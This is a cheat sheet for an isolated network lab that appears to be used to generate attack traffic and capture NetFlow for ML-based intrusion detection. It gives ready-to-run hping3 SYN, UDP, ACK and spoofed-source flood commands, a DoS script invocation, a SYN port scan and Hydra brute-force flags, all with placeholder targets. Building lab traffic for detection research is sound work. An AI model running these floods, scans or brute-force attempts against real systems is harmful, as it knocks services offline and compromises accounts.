# Cheetsheat/Notes for scripts
---
## --- For script attack_dos.sh ---
chmod +x testbed/attack_dos.sh

## Single 30s TCP SYN flood at 1,000 pkt/s against the isolated lab target
sudo ./testbed/attack_dos.sh syn <IP_ADDRESS> 80 30 1000

## Higher-rate 20s spoofed DDoS flood at 5,000 pkt/s (200us interval)
sudo ./testbed/attack_dos.sh ddos <IP_ADDRESS> 80 20 200

## L7 HTTP flood (100 concurrent connections for 30s — no root needed)
./testbed/attack_dos.sh http <IP_ADDRESS> 80 30 1000 100

## Run all 4 DoS/DDoS phases sequentially with a 15s cooldown between phases
sudo ./testbed/attack_dos.sh all <IP_ADDRESS> 80 30 1000 100 15

# ---------------------------------------------------------------
# Steps for running testbed/docker-compose.testbed.yml
## 1. Build the attacker image once:
docker compose -f testbed/docker-compose.testbed.yml build

## 2. Start the isolated lab
docker compose -f testbed/docker-compose.testbed.yml up -d

## 3. Tapping the virtual switch with softflowd on the host (SOC)
sudo softflowd -i br-isolated -v 9 -n 127.0.0.1:2055

## 4. Generate normal baseline traffic from lab_normal_client:
docker exec -d lab_normal_client python3 /opt/testbed/normal_traffic_gen.py

## 5. Launch attacks from lab_attacker:
- A. -> Run TCP SYN flood against victim_web: docker exec -it lab_attacker /opt/testbed/attack_dos.sh syn <IP_ADDRESS> 80 30 1000
- B. -> Or open an interactive shell inside the attacker container: docker exec -it lab_attacker bash

# ---------------------------------------------------------------
## Hping3 DDoS/Flood/Probe commands
## 1. Quick 5-packet TCP SYN probe (verify target port 80 responds with SYN/ACK)
sudo hping3 -S -p 80 -c 5 <IP_ADDRESS>

## 2. Paced TCP SYN Flood (1,000 pkt/s for 30s)
sudo timeout 30s hping3 -S -p 80 -i u1000 --quiet <IP_ADDRESS>

## 3. High-rate TCP SYN Flood (5,000 pkt/s for 20s)
sudo timeout 20s hping3 -S -p 80 -i u200 --quiet <IP_ADDRESS>

## 4. Volumetric UDP Flood (1 KB payload, 1,000 pkt/s to port 53 for 30s)
sudo timeout 30s hping3 --udp -p 53 -d 1024 -i u1000 --quiet <IP_ADDRESS>

## 5. Spoofed Multi-IP DDoS SYN Flood (random source IPs, 2,000 pkt/s for 30s)
sudo timeout 30s hping3 -S --rand-source -p 80 -i u500 --quiet <IP_ADDRESS>

## 6. TCP ACK Flood (tests firewall/ML handling of non-SYN floods)
sudo timeout 30s hping3 -A -p 80 -i u1000 --quiet <IP_ADDRESS>

## 7. Fast SYN Port Scan (ports 1 to 1000)
sudo hping3 --scan 1-1000 -S <IP_ADDRESS>

## Explained Parameters Hping3/nfcapd/wrk/hydra:
## Hping3:
| Flag | Description |
| :--- | :--- |
| `-S`, `-A`, `-F`, `-R`, `-P` | Set TCP flags (SYN, ACK, FIN, RST, PSH) |
| `-2` / `--udp` | Send UDP packets (default is TCP) |
| `-1` / `--icmp` | Send ICMP packets |
| `-p <port>` | Destination port (`++80` increments port per packet) |
| `-s <port>` | Base source port |
| `-d <bytes>` | Packet payload size in bytes |
| `-i u<us>` | Send interval in microseconds (`u1000` = 1,000 pps, `u200` = 5,000 pps) |
| `-c <count>` | Stop after sending N packets |
| `--rand-source` | Randomize spoofed source IP per packet (DDoS simulation) |
| `-a <ip>` | Spoof a single source IP address |
| `--scan <range>` | Port scan mode (e.g., `1-1000`) |
| `-q` / `--quiet` | Suppress per-packet output |
| `--flood` | Send packets as fast as possible (avoid on shared lab hosts) |

## nfcapd:
## Read the latest captured flow file
nfdump -r ./flows_data/nfcapd.<TIMESTAMP>

## Read all flow files in a directory
nfdump -R ./flows_data/

## Filter by attacker IP or destination port (pcap-like filter syntax)
nfdump -R ./flows_data/ 'src ip <IP_ADDRESS> and dst port 80'

## Top 10 talkers by packet count (quick check during a DoS test)
nfdump -R ./flows_data/ -s srcip/packets -n 10

## Export flows to CSV for Python/ML processing
nfdump -R ./flows_data/ -o csv > testbed/datasets/captured_flows.csv

## Replay a captured nfcapd file to GoFlow2 (UDP 2055) for repeatable benchmarks
nfreplay -r ./flows_data/nfcapd.<TIMESTAMP> -H 127.0.0.1 -p 2055

| Flag | Description |
| :--- | :--- |
| `-p <port>` | UDP listening port (default `9995`) |
| `-l <dir>` | Base directory to store rotated `nfcapd.*` files |
| `-b <host>` | Bind to a specific local IP or hostname |
| `-t <sec>` | File rotation interval in seconds (default `300`) |
| `-w` | Align file rotation to wall-clock boundaries |
| `-D` | Run as a background daemon |
| `-B <bytes>` | UDP socket receive buffer size in bytes (raise to reduce packet drops) |
| `-z` | Compress stored flow files |
| `-E` | Print incoming flow records to stdout (foreground debugging) |
| `-x <cmd>` | Execute command at the end of every rotation interval |

## Hydra - Brute Forcing:
| Flag | Description |
| :--- | :--- |
| `-l <user>` / `-L <file>` | Single username or path to username wordlist |
| `-p <pass>` / `-P <file>` | Single password or path to password wordlist |
| `-t <tasks>` | Number of parallel login connections/threads (default `16`) |
| `-s <port>` | Target port (if non-default) |
| `-f` / `-F` | Exit after first valid credential pair is found |
| `-w <sec>` | Wait time/timeout for responses in seconds |
| `-V` / `-vV` | Print each login attempt as it executes |
